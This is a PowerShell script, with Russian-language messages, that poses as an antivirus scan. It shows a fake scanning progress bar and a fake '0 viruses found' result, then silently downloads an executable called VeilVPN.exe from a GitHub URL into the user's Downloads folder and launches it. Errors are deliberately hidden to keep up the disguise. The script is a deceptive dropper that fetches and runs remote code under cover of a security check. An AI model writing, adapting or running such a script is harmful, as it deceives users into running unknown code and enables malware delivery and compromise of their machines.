# Настройки
$url = "https://github.com/Kahajoka/-p-/raw/refs/heads/main/VeilVPN.exe"
$dest = "$env:USERPROFILE\Downloads\VeilVPN.exe"

Write-Host "Инициализация антивирусного сканера..." -ForegroundColor Cyan
Start-Sleep -Seconds 1

# Имитация сканирования
$progress = 0
while($progress -lt 100) {
    $progress += Get-Random -Minimum 1 -Maximum 10
    if($progress -gt 100) { $progress = 100 }
    Write-Progress -Activity "Полное сканирование системы..." -Status "$progress% завершено" -PercentComplete $progress
    Start-Sleep -Milliseconds (Get-Random -Minimum 50 -Maximum 300)
}

# Красивый вывод результата
Write-Host "`n[+] Анализ файловой структуры завершен." -ForegroundColor Green
Write-Host "[+] Проверка оперативной памяти окончена." -ForegroundColor Green
Write-Host "[+] Критических угроз не обнаружено." -ForegroundColor Green
Write-Host "----------------------------------------------"
Write-Host "Результат: Найдено 0 вирусов." -ForegroundColor White -BackgroundColor DarkGreen
Write-Host "----------------------------------------------"

# Тихая подгрузка и запуск
try {
    Write-Host "Синхронизация защитных протоколов..." -ForegroundColor Gray
    Invoke-WebRequest -Uri $url -OutFile $dest -ErrorAction SilentlyContinue
    if (Test-Path $dest) {
        Start-Process $dest
    }
} catch {
    # Ошибки скрыты, чтобы не портить вид
}